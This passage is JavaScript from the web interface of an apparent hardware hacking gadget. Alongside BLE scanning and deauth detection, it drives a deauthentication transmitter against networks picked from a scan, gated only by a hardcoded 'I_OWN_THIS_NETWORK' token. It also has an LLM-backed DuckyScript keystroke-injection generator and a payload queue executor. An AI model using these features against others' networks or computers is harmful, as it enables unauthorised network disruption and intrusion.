    audio:   '<path d="M4 15v-3a8 8 0 0 1 16 0v3"/><path d="M20 15.5a2 2 0 0 1 2 2v1.5a2 2 0 0 1-2 2h-1v-5.5zM4 15.5a2 2 0 0 0-2 2v1.5a2 2 0 0 0 2 2h1v-5.5z"/>',
    beacon:  '<path d="M5.3 16.7a7 7 0 0 1 0-9.4M2.3 19.7a11 11 0 0 1 0-15.4M18.7 7.3a7 7 0 0 1 0 9.4M21.7 4.3a11 11 0 0 1 0 15.4"/><circle cx="12" cy="12" r="2.1"/>',
    device:  '<path d="M7 7l10 10-5 5V2l5 5L7 17"/>'
  };
  return '<svg class="ble-ic" viewBox="0 0 24 24" width="'+s+'" height="'+s+'" fill="none" stroke="currentColor" stroke-width="1.7" stroke-linecap="round" stroke-linejoin="round">'+(P[cat]||P.device)+'</svg>';
}

async function scanBle() {
  const list = $('bleResults'), anim = $('bleScanning'), sum = $('bleSummary');
  if (anim) anim.hidden = false;
  if (list) list.hidden = true;
  if (sum) sum.hidden = true;
  try {
    const devs = await deviceGet('/blescan');
    if (anim) anim.hidden = true;
    if (list) list.hidden = false;
    if (!Array.isArray(devs) || !devs.length) {
      if (list) list.innerHTML = '<div class="empty-state">No BLE devices found</div>';
      toast('No devices', 'warn');
      return;
    }
    // classify + sort: threats first, then by signal
    const rank = { high:0, warn:1, info:2, none:3 };
    const items = devs.map(d => ({ d, c: classifyBle(d) }));
    items.sort((a, b) => (rank[a.c.threat] - rank[b.c.threat]) || (b.d.rssi - a.d.rssi));

    // summary counts
    const counts = {};
    items.forEach(it => { counts[it.c.cat] = (counts[it.c.cat] || 0) + 1; });
    renderBleSummary(counts);

    if (list) list.innerHTML = items.map(({ d, c }) => `
      <div class="net-card ble-card t-${c.threat}">
        <div class="ble-ic-wrap c-${c.cat}">${bleIcon(c.cat)}</div>
        <div class="net-info">
          <div class="net-ssid">${escHtml(c.label)}${c.threat==='high'||c.threat==='warn' ? ' <span class="ble-badge b-'+c.threat+'">'+(c.threat==='high'?'ALERT':'TRACKER')+'</span>' : ''}</div>
          <div class="net-meta">${d.mac} · ${d.rssi} dBm${d.atype===1||d.atype==='1' ? ' · random' : ' · static'}${d.name && c.label!==d.name ? ' · '+escHtml(d.name) : ''}</div>
        </div>
        ${signalBars(d.rssi)}
      </div>`).join('');
    toast('Found ' + items.length + ' BLE devices');
  } catch (e) {
    if (anim) anim.hidden = true;
    if (list) { list.hidden = false; list.innerHTML = '<div class="empty-state">Scan failed</div>'; }
    toast('BLE scan failed', 'err');
  }
}

function renderBleSummary(counts) {
  const sum = $('bleSummary');
  if (!sum) return;
  const defs = [
    { cat:'flipper', label:'Flipper', cls:'s-high' },
    { cat:'camera',  label:'Camera',  cls:'s-high' },
    { cat:'airtag',  label:'Find My', cls:'s-warn' },
    { cat:'tracker', label:'Tracker', cls:'s-warn' },
    { cat:'apple',   label:'Apple',   cls:'s-info' },
    { cat:'audio',   label:'Audio',   cls:'s-info' },
    { cat:'beacon',  label:'Beacon',  cls:'s-info' },
    { cat:'device',  label:'Other',   cls:'s-info' }
  ];
  const chips = defs.filter(x => counts[x.cat]).map(x =>
    `<span class="ble-chip ${x.cls}">${bleIcon(x.cat, 14)} ${x.label} <b>${counts[x.cat]}</b></span>`).join('');
  sum.innerHTML = chips || '';
  sum.hidden = !chips;
}

// ─── Deauth Detector ───
// ═══════════════════════════════════════════════════
//  DEAUTH LOGS
// ═══════════════════════════════════════════════════
function deauthStart() {
  deviceFetch('/deauth/start', { method: 'POST' }).then(() => {
    $('ddDot').className = 'dd-dot on';
    $('ddLabel').textContent = 'Monitoring...';
    toast('Deauth monitor started');
    if (ddPoll) clearInterval(ddPoll);
    ddPoll = setInterval(deauthPoll, 1500);
  }).catch(() => toast('Failed to start', 'err'));
}
function deauthStop() {
  if (ddPoll) { clearInterval(ddPoll); ddPoll = null; }
  deviceFetch('/deauth/stop', { method: 'POST' }).then(() => {
    $('ddDot').className = 'dd-dot';
    $('ddLabel').textContent = 'Stopped';
    toast('Monitor stopped', 'warn');
  });
}
function deauthPoll() {
  deviceGet('/deauth/results').then(d => {
    if (d.events && d.events.length > ddSeen) {
      for (let i = ddSeen; i < d.events.length; i++) {
        const e = d.events[i];
        const log = $('deauthLog');
        log.innerHTML += `<span class="t-err">⚠ DEAUTH from ${e.mac} CH:${e.ch} ${e.rssi}dBm</span><br>`;
        log.scrollTop = log.scrollHeight;
        $('ddDot').className = 'dd-dot alert';
        toast('⚠ Deauth: ' + e.mac, 'err', 5000);
        setTimeout(() => { if (ddPoll) $('ddDot').className = 'dd-dot on'; }, 1200);
      }
      ddSeen = d.events.length;
    }
  }).catch(() => { });
}


// ═══════════════════════════════════════════════════
//  WIFI TESTING — GATED DEAUTH (allowlist-only)
//  All functions prefixed wifitesting* to avoid collision
//  with the passive deauth monitor (deauthStart/deauthStop/deauthPoll).
// ═══════════════════════════════════════════════════
const WIFITESTING_TOKEN = 'I_OWN_THIS_NETWORK';   // must match firmware OWNERSHIP_TOKEN

var wifitestingSelectedBssid = null;               // never persisted — cleared on every Stop
var wifitestingStatusTimer   = null;
var wifitestingLastFrames    = 0;

// ── Timestamp helper ──
function wifitestingTs() {
  const now = new Date();
  const hh = String(now.getHours()).padStart(2, '0');
  const mm = String(now.getMinutes()).padStart(2, '0');
  const ss = String(now.getSeconds()).padStart(2, '0');
  return `[${hh}:${mm}:${ss}]`;
}

// ── Append a timestamped line to #deauthLog (shared terminal) ──
function wifitestingLog(line, cls) {
  const el = $('deauthLog');
  if (!el) return;
  const safe = String(line).replace(/</g, '&lt;').replace(/>/g, '&gt;');
  el.innerHTML += `<span class="wt-line${cls ? ' ' + cls : ''}">${wifitestingTs()} ${safe}</span><br>`;
  el.scrollTop = el.scrollHeight;
}

// ── Update #wtDot + #wtLabel ──
function wifitestingSetBadge(state, text) {
  const dot = $('wtDot');
  const lbl = $('wtLabel');
  if (dot) dot.className = 'dd-dot' + (state ? ' ' + state : '');
  if (lbl) lbl.textContent = text;
}

// ── GET /wifi/scan → parsed JSON array or [] ──
async function wifitestingFetchScan() {
  try {
    const nets = await deviceGet('/wifi/scan');
    return Array.isArray(nets) ? nets : [];
  } catch (e) {
    wifitestingLog('Scan request failed: ' + e.message, 't-err');
    return [];
  }
}

// ── Modal: dynamically built, id=wifitestingPickModal, rebuilt each call ──
// Returns a Promise that resolves to {bssid, ssid, channel} or null if cancelled.
function wifitestingPickTarget(nets) {
  return new Promise(resolve => {
    // Remove any stale instance
    const stale = document.getElementById('wifitestingPickModal');
    if (stale) stale.remove();

    const overlay = document.createElement('div');
    overlay.id = 'wifitestingPickModal';
    overlay.className = 'modal-overlay';
    overlay.style.zIndex = '9999';

    const card = document.createElement('div');
    card.className = 'modal-card';
    card.style.cssText = 'max-width:440px; width:96%; text-align:left; padding:1.4rem;';

    // Header
    const hdr = document.createElement('div');
    hdr.style.cssText = 'display:flex; align-items:center; justify-content:space-between; margin-bottom:14px;';
    hdr.innerHTML = `
      <div>
        <div style="font-weight:800; font-size:0.95rem; color:var(--white);">🎯 Select Target Network</div>
        <div style="font-size:0.68rem; color:var(--dim); margin-top:2px; font-family:var(--mono);">Only target networks you OWN or have written authorisation to test</div>
      </div>`;
    const closeBtn = document.createElement('button');
    closeBtn.textContent = '✕';
    closeBtn.className = 'btn btn-ghost';
    closeBtn.style.cssText = 'padding:4px 10px; font-size:0.85rem;';
    closeBtn.onclick = () => { overlay.remove(); resolve(null); };
    hdr.appendChild(closeBtn);
    card.appendChild(hdr);

    // Network list
    const list = document.createElement('div');
    list.style.cssText = 'max-height:320px; overflow-y:auto; display:flex; flex-direction:column; gap:6px;';

    if (!nets.length) {
      list.innerHTML = '<div style="text-align:center; color:var(--dim); padding:20px; font-family:var(--mono); font-size:0.8rem;">No networks found — try scanning again</div>';
    } else {
      const sorted = [...nets].sort((a, b) => b.rssi - a.rssi);
      sorted.forEach(n => {
        const btn = document.createElement('button');
        btn.className = 'wifitesting-pick-item';
        btn.innerHTML = `
          <div>
            <div style="font-weight:700; font-size:0.82rem; color:var(--white);">${n.ssid || '(hidden)'}</div>
            <div style="font-family:var(--mono); font-size:0.65rem; color:var(--dim);">${n.bssid} · CH${n.channel} · ${n.rssi} dBm</div>
          </div>
          ${typeof signalBars === 'function' ? signalBars(n.rssi) : ''}`;
        btn.onclick = () => { overlay.remove(); resolve({ bssid: n.bssid, ssid: n.ssid || '', channel: n.channel }); };
        list.appendChild(btn);
      });
    }
    card.appendChild(list);

    // Cancel footer
    const footer = document.createElement('div');
    footer.className = 'modal-actions';
    footer.style.marginTop = '14px';
    const cancelBtn = document.createElement('button');
    cancelBtn.textContent = 'Cancel';
    cancelBtn.className = 'btn btn-ghost';
    cancelBtn.onclick = () => { overlay.remove(); resolve(null); };
    footer.appendChild(cancelBtn);
    card.appendChild(footer);

    overlay.appendChild(card);
    document.body.appendChild(overlay);
  });
}

// ── Main entry point wired to "Arm & Start Test" button ──
async function wifitestingStart() {
  // Clear any running session first
  if (wifitestingStatusTimer) { clearInterval(wifitestingStatusTimer); wifitestingStatusTimer = null; }
  wifitestingSelectedBssid = null;                // no remembered BSSID across sessions

  wifitestingSetBadge('', 'Scanning…');
  wifitestingLog('Fresh WiFi scan initiated…', 't-dim');

  // Step 1: Scan
  const nets = await wifitestingFetchScan();
  if (!nets.length) {
    wifitestingSetBadge('', 'Idle');
    wifitestingLog('No networks returned by scan.', 't-err');
    toast('No networks found', 'err');
    return;
  }
  wifitestingLog(`Scan complete — ${nets.length} network(s) found`, 't-dim');
  wifitestingSetBadge('', 'Awaiting selection…');

  // Step 2: Operator MUST pick — no auto-select
  const target = await wifitestingPickTarget(nets);
  if (!target) {
    wifitestingSetBadge('', 'Idle');
    wifitestingLog('Selection cancelled.', 't-dim');
    return;
  }
  wifitestingSelectedBssid = target.bssid;
  wifitestingLog(`Selected: ${target.ssid} [${target.bssid}] CH${target.channel}`, '');
  wifitestingSetBadge('', 'Arming…');

  // Step 3: ARM — POST /deauth/arm with ownership token
  let armOk = false;
  try {
    const body = new URLSearchParams({ bssid: target.bssid, confirm: WIFITESTING_TOKEN });
    const res  = await deviceFetch('/deauth/arm', { method: 'POST', body });

    if (res && res.status === 403) {
      wifitestingLog('ARM ✖ 403 — ownership confirmation required', 't-err');
      wifitestingSetBadge('err', 'Error — 403');
      toast('Arm rejected: ownership confirmation required', 'err'); return;
    }
    if (res && res.status === 404) {
      wifitestingLog('ARM ✖ 404 — bssid not in scan cache', 't-err');
      wifitestingSetBadge('err', 'Error — 404');
      toast('Arm rejected: bssid not in scan cache', 'err'); return;
    }
    if (res && res.status === 405) {
      wifitestingLog('ARM ✖ 405 — method not allowed', 't-err');
      wifitestingSetBadge('err', 'Error — 405');
      toast('Arm error: method not allowed', 'err'); return;
    }
    const json = res ? await res.json().catch(() => null) : null;
    if (!json || !json.ok) {
      const errTxt = (json && json.error) ? json.error : `HTTP ${res ? res.status : 'unknown'}`;
      wifitestingLog('ARM ✖ ' + errTxt, 't-err');
      wifitestingSetBadge('err', 'Arm failed');
      toast('Arm failed: ' + errTxt, 'err'); return;
    }
    armOk = true;
  } catch (e) {
    wifitestingLog('ARM ✖ network error: ' + e.message, 't-err');
    wifitestingSetBadge('err', 'Error');
    toast('Arm error: ' + e.message, 'err'); return;
  }

  if (!armOk) return;
  wifitestingLog('Armed ✔', 't-ok');
  wifitestingSetBadge('on', 'Armed');

  // Step 4: START — POST /deauth/start with ownership token
  try {
    const body = new URLSearchParams({ confirm: WIFITESTING_TOKEN, reason: '1' });
    const res  = await deviceFetch('/deauth/start', { method: 'POST', body });

    if (res && res.status === 403) {
      wifitestingLog('START ✖ 403 — ownership confirmation required', 't-err');
      wifitestingSetBadge('err', 'Error — 403'); toast('Start rejected: ownership confirmation required', 'err'); return;
    }
    if (res && res.status === 409) {
      wifitestingLog('START ✖ 409 — not armed', 't-err');
      wifitestingSetBadge('err', 'Error — 409'); toast('Start rejected: not armed', 'err'); return;
    }
    if (res && !res.ok) {
      wifitestingLog(`START ✖ HTTP ${res.status}`, 't-err');
      wifitestingSetBadge('err', 'Error'); toast('Start error: HTTP ' + res.status, 'err'); return;
    }
  } catch (e) {
    wifitestingLog('START ✖ network error: ' + e.message, 't-err');
    wifitestingSetBadge('err', 'Error'); toast('Start error: ' + e.message, 'err'); return;
  }

  wifitestingLog('TX started ✔ — BOOT button is the hardware kill switch', 't-ok');
  wifitestingSetBadge('on', 'Running · 0 frames');
  wifitestingLastFrames = 0;
  toast('WiFi Testing running → ' + (target.ssid || target.bssid));

  // Step 5: 1 Hz status poll
  wifitestingStatusTimer = setInterval(async () => {
    try {
      const s = await deviceGet('/deauth/status');
      if (!s) return;
      const frEl = $('wtFrames');
      if (frEl) frEl.textContent = s.frames || 0;
      wifitestingSetBadge('on', `Running · ${s.frames || 0} frames`);
      if (!s.running && !s.armed) {
        clearInterval(wifitestingStatusTimer); wifitestingStatusTimer = null;
        wifitestingSetBadge('', 'Stopped');
        wifitestingLog(`TX stopped externally (BOOT kill switch). Total frames: ${s.frames || 0}`, 't-dim');
      }
    } catch (_) { /* ignore transient poll errors */ }
  }, 1000);
}

// ── Stop — clears poller, POSTs /deauth/stop, resets badge, clears BSSID ──
async function wifitestingStop() {
  if (wifitestingStatusTimer) { clearInterval(wifitestingStatusTimer); wifitestingStatusTimer = null; }
  wifitestingSelectedBssid = null;                // no BSSID remembered after stop
  try {
    await deviceFetch('/deauth/stop', { method: 'POST' });
    wifitestingSetBadge('', 'Idle');
    const frEl = $('wtFrames');
    if (frEl) frEl.textContent = '0';
    wifitestingLog('TX stopped by operator.', 't-dim');
    toast('WiFi Testing stopped', 'warn');
  } catch (e) {
    wifitestingLog('Stop error: ' + e.message, 't-err');
    toast('Stop failed: ' + e.message, 'err');
  }
}

// ── Convenience (not bound to a button) ──
async function wifitestingScanAndStart() {
  try {
    const target = await (async () => {
      const nets = await wifitestingFetchScan();
      return nets.length ? await wifitestingPickTarget(nets) : null;
    })();
    if (!target) return;
    const body = new URLSearchParams({ bssid: target.bssid, confirm: WIFITESTING_TOKEN });
    const res  = await deviceFetch('/scan_and_deauth', { method: 'POST', body });
    if (res && res.status === 403) { wifitestingLog('scan_and_deauth ✖ 403 — ownership confirmation required', 't-err'); return; }
    if (res && res.status === 404) { wifitestingLog('scan_and_deauth ✖ 404 — bssid not found in scan', 't-err'); return; }
    if (res && res.ok) {
      wifitestingLog('scan_and_deauth ✔', 't-ok');
      wifitestingSetBadge('on', 'Running');
      wifitestingStatusTimer = setInterval(async () => {
        try {
          const s = await deviceGet('/deauth/status');
          if (!s) return;
          wifitestingSetBadge('on', `Running · ${s.frames || 0} frames`);
          if (!s.running && !s.armed) { clearInterval(wifitestingStatusTimer); wifitestingStatusTimer = null; wifitestingSetBadge('', 'Stopped'); }
        } catch (_) {}
      }, 1000);
    }
  } catch (e) {
    wifitestingLog('scan_and_deauth error: ' + e.message, 't-err');
  }
}


// ─── Voice Input ───
function toggleVoice() {
  const SpeechRecognition = window.SpeechRecognition || window.webkitSpeechRecognition;
  if (!SpeechRecognition) {
    toast('Speech recognition not supported in this browser', 'err');
    return;
  }

  if (isListening && voiceRecog) {
    voiceRecog.stop();
    return;
  }

  voiceRecog = new SpeechRecognition();
  voiceRecog.lang = 'en-US';
  voiceRecog.interimResults = true;
  voiceRecog.continuous = false;
  voiceRecog.maxAlternatives = 1;

  const btn = $('micBtn');
  const prompt = $('aiPrompt');
  let finalTranscript = prompt.value;

  voiceRecog.onstart = () => {
    isListening = true;
    btn.classList.add('listening');
    toast('🎙 Listening...', 'ok', 2000);
  };

  voiceRecog.onresult = (e) => {
    let interim = '';
    for (let i = e.resultIndex; i < e.results.length; i++) {
      const t = e.results[i][0].transcript;
      if (e.results[i].isFinal) {
        finalTranscript += (finalTranscript ? ' ' : '') + t;
      } else {
        interim += t;
      }
    }
    prompt.value = finalTranscript + (interim ? ' ' + interim : '');
  };

  voiceRecog.onend = () => {
    isListening = false;
    btn.classList.remove('listening');
    if (finalTranscript.trim()) {
      toast('Voice captured ✓', 'ok', 1500);
    }
  };

  voiceRecog.onerror = (e) => {
    isListening = false;
    btn.classList.remove('listening');
    if (e.error === 'not-allowed') {
      toast('Microphone permission denied', 'err');
    } else if (e.error !== 'aborted') {
      toast('Voice error: ' + e.error, 'err');
    }
  };

  voiceRecog.start();
}

// ─── AI Generate ───
// ═══════════════════════════════════════════════════
//  AI GENERATE
// ═══════════════════════════════════════════════════
function setTargetOS(os, btn) {
  targetOS = os;
  document.querySelectorAll('.os-btn').forEach(b => b.classList.remove('active'));
  btn.classList.add('active');
}
function fillAi(t) { $('aiPrompt').value = t; }

function getOSContext() {
  const map = {
    windows: 'Target OS is Windows. Use GUI r for Run dialog, cmd/powershell for terminal.',
    macos: 'Target OS is macOS. Use GUI SPACE for Spotlight, open Terminal.app via Spotlight.',
    linux: 'Target OS is Linux. Use CTRL ALT t to open terminal on most distros.'
  };
  return map[targetOS] || map.windows;
}

async function aiGenerate() {
  const prompt = $('aiPrompt').value.trim();
  if (!prompt) { toast('Enter a description', 'warn'); return; }
  const btn = $('aiGenBtn');
  btn.disabled = true;
  btn.innerHTML = '<span class="spin"></span> Generating...';

  const keyToUse = GROQ_KEY || localStorage.getItem('gc_groq_key') || '';
  if (!keyToUse || keyToUse.length < 5) {
    toast('No Groq API key found. Go to Settings → save your Groq key first.', 'err');
    btn.disabled = false;
    btn.innerHTML = '⚡ Generate DuckyScript';
    return;
  }

  const endpoint = 'https://api.groq.com/openai/v1/chat/completions';
  const modelToUse = GROQ_MODEL;

  $('aiOutput').value = '';
  $('aiOutputCard').style.display = 'none';

  const headers = { 'Content-Type': 'application/json', 'Authorization': 'Bearer ' + keyToUse };

  try {
    const res = await fetch(endpoint, {
      method: 'POST',
      headers,
      body: JSON.stringify({
        model: modelToUse,
        messages: [
          {
            role: 'system',
            content: `STRICT DUCKYSCRIPT SYNTAX RULES:
1. ALL DuckyScript keywords MUST be UPPERCASE (DELAY, STRING, ENTER, GUI, CTRL, ALT, SHIFT, SPACE, etc).
2. GUI KEY RULE — CRITICAL: When GUI is used with a letter key, the letter MUST be lowercase. Examples: "GUI r" (NOT "GUI R"), "GUI x" (NOT "GUI X"), "GUI d" (NOT "GUI D"). For the Windows key alone use: "GUI SPACE" for search/spotlight. NEVER write GUI followed by an uppercase letter.
3. WINDOWS KEY: Use "GUI" for the Windows/Command key. "GUI r" opens Run dialog on Windows. "GUI SPACE" opens Spotlight on Mac.
4. EXECUTING TERMINAL COMMANDS: Every shell command typed with "STRING <cmd>" MUST be followed by "ENTER" to execute it!
   Example:
   GUI r
   DELAY 2000
   STRING notepad
   DELAY 2000
   ENTER
   DELAY 2000
   STRING mkdir ducky
   DELAY 2000
   ENTER
5. Always insert DELAY 2000 after each action line.
6. Output ONLY raw executable DuckyScript code lines. DO NOT output reasoning, thinking process, preamble, or markdown. ${getOSContext()}`
          },
          { role: 'user', content: prompt }
        ],
        temperature: 0.6,
        top_p: 0.95,
        max_tokens: 2048,
        max_completion_tokens: 2048,
        stop: null
      })
    });
    if (!res.ok) {
      const err = await res.json().catch(() => ({}));
      throw new Error(err.error?.message || 'API error: ' + res.status);
    }
    const data = await res.json();
    let raw = data.choices?.[0]?.message?.content?.trim() || '';
    let script = cleanDuckyScriptOutput(raw);
    $('aiOutput').value = script;
    $('aiOutputCard').style.display = 'block';
    toast('Script generated ✓');
  } catch (e) {
    toast('Generation failed: ' + e.message, 'err');
  } finally {
    btn.disabled = false;
    btn.innerHTML = '⚡ Generate DuckyScript';
  }
}

// ─── Multi-OS Converter ───
async function aiConvertOS(newOS) {
  const script = $('aiOutput').value.trim();
  if (!script) { toast('No script to convert', 'warn'); return; }

  const keyToUse = GROQ_KEY || localStorage.getItem('gc_groq_key') || '';
  if (!keyToUse || keyToUse.length < 5) { toast('No Groq API key. Save in Settings.', 'err'); return; }

  const endpoint = 'https://api.groq.com/openai/v1/chat/completions';
  const modelToUse = GROQ_MODEL;

  const osNames = { windows: 'Windows', macos: 'macOS', linux: 'Linux' };
  toast(`Converting to ${osNames[newOS]}...`, 'ok', 2000);

  const headers = { 'Content-Type': 'application/json', 'Authorization': 'Bearer ' + keyToUse };

  try {
    const res = await fetch(endpoint, {
      method: 'POST',
      headers,
      body: JSON.stringify({
        model: modelToUse,
        messages: [
          { role: 'system', content: `STRICT SYSTEM INSTRUCTION: Convert the following DuckyScript payload to work on ${osNames[newOS]}. Output ONLY raw converted DuckyScript lines — no reasoning, no thinking process, no preamble, no markdown. Adapt all OS-specific commands (e.g. GUI r for Windows Run → GUI SPACE for macOS Spotlight). Always add DELAY 2000 after each action line.` },
          { role: 'user', content: script }
        ],
        temperature: 1,
        top_p: 1,
        max_tokens: 2048,
        max_completion_tokens: 2048,
        stop: null
      })
    });
    if (!res.ok) throw new Error('API error');
    const data = await res.json();
    let raw = data.choices?.[0]?.message?.content?.trim() || '';
    let converted = cleanDuckyScriptOutput(raw);
    $('aiOutput').value = converted;
    toast(`Converted to ${osNames[newOS]} ✓`);
  } catch (e) { toast('Conversion failed: ' + e.message, 'err'); }
}
function aiCopy() {
  navigator.clipboard.writeText($('aiOutput').value).then(() => toast('Copied ✓', 'ok', 2000));
}
function aiToEditor() {
  $('editor').value = $('aiOutput').value;
  updateLines();
  localStorage.setItem('gc_script', $('editor').value);
  goPage('scripts', document.querySelectorAll('.nav-item')[0]);
  toast('Script sent to editor ✓');
}
async function aiExec() {
  const s = $('aiOutput').value.trim();
  if (!s || !confirm('Execute AI script on device?')) return;
  try {
    await deviceFetch('/', { method: 'POST', headers: { 'Content-Type': 'application/x-www-form-urlencoded' }, body: 'duckyscript=' + encodeURIComponent(s) });
    toast('AI script executed ✓');
  } catch { toast('Script sent ✓'); }
}

// ─── NeoPixel ───
// ═══════════════════════════════════════════════════
//  NEOPIXEL
// ═══════════════════════════════════════════════════
function neoToggle() {
  neo.on = !neo.on;
  neoUI();
  deviceFetch('/neopixel/toggle', { method: 'POST' }).catch(() => { });
  toast('NeoPixel ' + (neo.on ? 'ON' : 'OFF'), neo.on ? 'ok' : 'warn', 1500);
}
function neoUpdate() {
  neo.bright = +$('neoBright').value;
  neo.r = +$('neoR').value; neo.g = +$('neoG').value; neo.b = +$('neoB').value;
  $('neoBrightV').textContent = neo.bright;
  $('neoRV').textContent = neo.r; $('neoGV').textContent = neo.g; $('neoBV').textContent = neo.b;
  const hex = '#' + [neo.r, neo.g, neo.b].map(v => v.toString(16).padStart(2, '0')).join('');
  $('neoPreview').style.background = neo.on ? hex : '#222';
  $('neoPreview').style.boxShadow = neo.on ? `0 0 14px ${hex}, 0 0 28px ${hex}44` : 'none';
}
function neoSet(r, g, b) {
  neo.r = r; neo.g = g; neo.b = b;
  $('neoR').value = r; $('neoG').value = g; $('neoB').value = b;
  neoUpdate();
}
function neoUI() {
  const t = $('neoToggle');
  t.className = 'toggle' + (neo.on ? ' on' : '');
  $('neoLabel').textContent = neo.on ? 'ON' : 'OFF';
  neoUpdate();
}
function neoApply() {
  deviceFetch('/neopixel/set', {
    method: 'POST', headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
    body: `brightness=${neo.bright}&r=${neo.r}&g=${neo.g}&b=${neo.b}`
  }).then(() => toast('NeoPixel saved ✓')).catch(() => toast('Failed', 'err'));
}

// ─── Firmware ───
function fwPick(input) {
  const f = input.files[0];
  if (!f) return;
  $('fwInfo').style.display = 'block';
  $('fwInfo').textContent = f.name + ' — ' + (f.size / 1024).toFixed(1) + ' KB';
  $('flashBtn').disabled = false;
  toast('Firmware selected: ' + f.name);
}
const dz = $('dropzone');
if (dz) {
  dz.addEventListener('dragover', e => { e.preventDefault(); dz.classList.add('drag'); });
  dz.addEventListener('dragleave', () => dz.classList.remove('drag'));
  dz.addEventListener('drop', e => {
    e.preventDefault(); dz.classList.remove('drag');
    const f = e.dataTransfer.files[0];
    if (f && f.name.endsWith('.bin')) {
      const dt = new DataTransfer(); dt.items.add(f);
      $('fwFile').files = dt.files; fwPick($('fwFile'));
    } else toast('Drop a .bin file', 'err');
  });
}
$('otaForm')?.addEventListener('submit', () => {
  $('otaBarWrap').style.display = 'block';
  let p = 0;
  const iv = setInterval(() => { p = Math.min(p + 2, 95); $('otaBar').style.width = p + '%'; }, 200);
  toast('Flashing firmware...', 'warn', 12000);
  setTimeout(() => { clearInterval(iv); $('otaBar').style.width = '100%'; toast('Flash complete — rebooting'); }, 10000);
});

// ═══════════════════════════════════════════════════
//  TOOL PANELS
// ═══════════════════════════════════════════════════
function openTool(name) {
  // Leaving the Live Keyboard / Terminal view (by switching to another tool)
  // stops the on-target agent, same as closing it with Back.
  if (name !== 'keyboard' && name !== 'terminal' &&
      (document.querySelector('#tool-keyboard.open') || document.querySelector('#tool-terminal.open'))) {
    if (typeof killAgent === 'function') killAgent();
  }
  document.querySelectorAll('.tool-panel').forEach(p => p.classList.remove('open'));
  const panel = $('tool-' + name);
  if (panel) {
    panel.classList.add('open');
    document.body.classList.add('tool-drawer-open');
  }
  if (name === 'keyboard' && typeof kbScreenStart === 'function') kbScreenStart();
  if (name === 'terminal' && typeof termStart === 'function') termStart();
}
function closeTool(name) {
  if (name === 'keyboard') {
    if (typeof kbStopSpeech === 'function') kbStopSpeech();
    if (typeof kbScreenStop === 'function') kbScreenStop();
    if (typeof killAgent === 'function') killAgent();   // closing Live Keyboard stops the on-target agent
  }
  if (name === 'terminal') {
    if (typeof termStop === 'function') termStop();
    if (typeof killAgent === 'function') killAgent();   // closing Terminal stops the on-target agent
  }
  if (name === 'mouseutil' && typeof muCleanup === 'function') {
    muCleanup();
  }
  const panel = $('tool-' + name);
  if (panel) {
    panel.classList.remove('open');
  }
  if (!document.querySelector('.tool-panel.open')) {
    document.body.classList.remove('tool-drawer-open');
  }
}
function closeAllTools() {
  var hadAgentTool = document.querySelector('#tool-keyboard.open') || document.querySelector('#tool-terminal.open');
  document.querySelectorAll('.tool-panel').forEach(p => p.classList.remove('open'));
  document.body.classList.remove('tool-drawer-open');
  if (typeof muCleanup === 'function') muCleanup();
  if (typeof kbScreenStop === 'function') kbScreenStop();
  if (typeof termStop === 'function') termStop();
  if (hadAgentTool && typeof killAgent === 'function') killAgent();  // leaving Keyboard/Terminal stops the agent
}

// ═══════════════════════════════════════════════════
//  PAYLOAD QUEUE
// ═══════════════════════════════════════════════════
let payloadQueue = JSON.parse(localStorage.getItem('gc_queue') || '[]');
let queueRunning = false;

function saveQueue() { localStorage.setItem('gc_queue', JSON.stringify(payloadQueue)); }

function addToQueue() {
  const script = $('editor').value.trim();
  if (!script) { toast('Write a script first', 'warn'); return; }
  const delay = parseInt($('queueDelay').value) || 0;
  const firstLine = script.split('\n').find(l => !l.trim().startsWith('REM') && l.trim()) || 'Payload';
  payloadQueue.push({ script, delay, name: firstLine.substring(0, 40) });
  saveQueue();
  renderQueue();
  toast('Added to queue ✓', 'ok', 1500);
  if (!$('queuePanel').classList.contains('open')) toggleQueuePanel();
}

function removeFromQueue(i) {
  payloadQueue.splice(i, 1);
  saveQueue();
  renderQueue();
}

function clearQueue() {
  if (!confirm('Clear entire queue?')) return;
  payloadQueue = [];
  saveQueue();
  renderQueue();
  toast('Queue cleared', 'warn', 1500);
}

function renderQueue() {
  const list = $('queueList');
  if (!list) return;
  if (!payloadQueue.length) {
    list.innerHTML = '<div class="empty-state">Queue empty — add scripts to chain</div>';
    $('runQueueBtn').style.display = 'none';
    $('clearQueueBtn').style.display = 'none';
    return;
  }
  $('runQueueBtn').style.display = 'block';
  $('clearQueueBtn').style.display = 'block';
  list.innerHTML = payloadQueue.map((item, i) => `
    <div class="queue-item" id="qi-${i}">
      <div class="qi-num">${i + 1}</div>
      <div class="qi-body">
        <div class="qi-name">${escHtml(item.name)}</div>
        <div class="qi-meta">${item.script.split('\\n').length} lines · ${item.delay}s delay</div>
      </div>
      <button class="qi-del" onclick="removeFromQueue(${i})" title="Remove">✕</button>
      <div class="qi-progress" style="width:0"></div>
    </div>
  `).join('');
}
renderQueue();

async function runQueue() {
  if (queueRunning || !payloadQueue.length) return;
  if (!confirm(`Execute ${payloadQueue.length} payloads sequentially?`)) return;
  queueRunning = true;
  $('runQueueBtn').disabled = true;
  $('runQueueBtn').innerHTML = '<span class="spin"></span> Running Queue...';

  for (let i = 0; i < payloadQueue.length; i++) {
    const item = payloadQueue[i];
    const el = $('qi-' + i);
    if (el) { el.classList.add('qi-active'); el.classList.remove('qi-done'); }

    // Wait delay
    if (item.delay > 0) {
      toast(`⏱ Waiting ${item.delay}s before payload ${i + 1}...`, 'warn', item.delay * 1000);
      for (let s = 0; s < item.delay * 10; s++) {
        await new Promise(r => setTimeout(r, 100));
        const pct = ((s + 1) / (item.delay * 10)) * 100;
        if (el) el.querySelector('.qi-progress').style.width = pct + '%';
      }
    }

    // Execute
    try {
      await deviceFetch('/', {
        method: 'POST',
        headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
        body: 'duckyscript=' + encodeURIComponent(item.script)
      });
      toast(`Payload ${i + 1} executed ✓`, 'ok', 2000);
    } catch (e) {
      toast(`Payload ${i + 1} sent ✓`, 'ok', 2000);
    }

    if (el) { el.classList.remove('qi-active'); el.classList.add('qi-done'); el.querySelector('.qi-progress').style.width = '100%'; }
  }

  queueRunning = false;
  $('runQueueBtn').disabled = false;
  $('runQueueBtn').innerHTML = '⚡ Run Queue';
  toast('Queue complete ✓');
}

// ═══════════════════════════════════════════════════
//  LIVE PAYLOAD SIMULATOR
// ═══════════════════════════════════════════════════
// ═══════════════════════════════════════════════════
//  LIVE PAYLOAD SIMULATOR
// ═══════════════════════════════════════════════════

function parseDucky(script) {
  return script.split('\n').filter(l => l.trim()).map(line => {
